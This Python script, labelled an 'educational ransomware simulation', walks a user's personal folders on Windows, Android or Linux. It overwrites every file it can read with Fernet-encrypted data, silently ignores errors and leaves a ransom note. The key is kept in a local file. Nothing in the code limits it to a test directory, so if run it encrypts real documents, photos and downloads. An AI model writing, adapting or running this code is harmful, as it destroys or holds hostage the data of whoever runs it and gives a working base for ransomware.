import os
from cryptography.fernet import Fernet

print("[+] Educational Ransomware Simulation Started...\n")

# ================== CROSS PLATFORM PATHS ==================
folders = []

# For Windows
if os.name == "nt":
    folders = [
        os.path.expanduser("~/Desktop"),
        os.path.expanduser("~/Documents"),
        os.path.expanduser("~/Pictures"),
        os.path.expanduser("~/Downloads"),
        os.path.expanduser("~/Music"),
        os.path.expanduser("~/Videos")
    ]

# For Android (Termux or similar)
elif "ANDROID_ROOT" in os.environ or os.path.exists("/sdcard"):
    folders = [
        "/sdcard/Download",
        "/sdcard/DCIM",
        "/sdcard/Pictures",
        "/sdcard/Documents",
        "/sdcard/Music",
        "/sdcard/Videos"
    ]

# For Linux / Kali
else:
    folders = [
        os.path.expanduser("~/Desktop"),
        os.path.expanduser("~/Documents"),
        os.path.expanduser("~/Pictures"),
        os.path.expanduser("~/Downloads"),
        os.path.expanduser("~/Videos")
    ]
# ========================================================
# ================== KEY MANAGEMENT ==================
key_file = "thekey.key"

if not os.path.exists(key_file):
    key = Fernet.generate_key()
    with open(key_file, "wb") as kf:
        kf.write(key)
    print(f"[+] New encryption key generated and saved as {key_file}")
else:
    with open(key_file, "rb") as kf:
        key = kf.read()
    print(f"[+] Using existing key from {key_file}")

fernet = Fernet(key)
# ===================================================

encrypted_count = 0

for folder in folders:
    if os.path.exists(folder):
        print(f"[Scanning] {folder}")
        for root, dirs, files in os.walk(folder):
            for file in files:
                file_path = os.path.join(root, file)
                # Skip our own files
                if file in ["ransomware.py", "decrypt.py", "thekey.key", "RANSOM_NOTE.txt"]:
                    continue
                try:
                    with open(file_path, "rb") as f:
                        data = f.read()
                    encrypted = fernet.encrypt(data)
                    with open(file_path, "wb") as f:
                        f.write(encrypted)
                    print(f"[Encrypted] {file_path}")
                    encrypted_count += 1
                except:
                    pass

# Create ransom note
with open("RANSOM_NOTE.txt", "w") as f:
    f.write("=== EDUCATIONAL RANSOMWARE SIMULATION ===\n\n")
    f.write("Your files have been encrypted for demonstration purpose.\n")
    f.write("Run decrypt.py with the correct key to recover your files.\n\n")
    f.write("This is only for learning - not for real malicious use.\n")

print(f"\n[+] Done! {encrypted_count} files encrypted.")
print("[+] RANSOM_NOTE.txt created")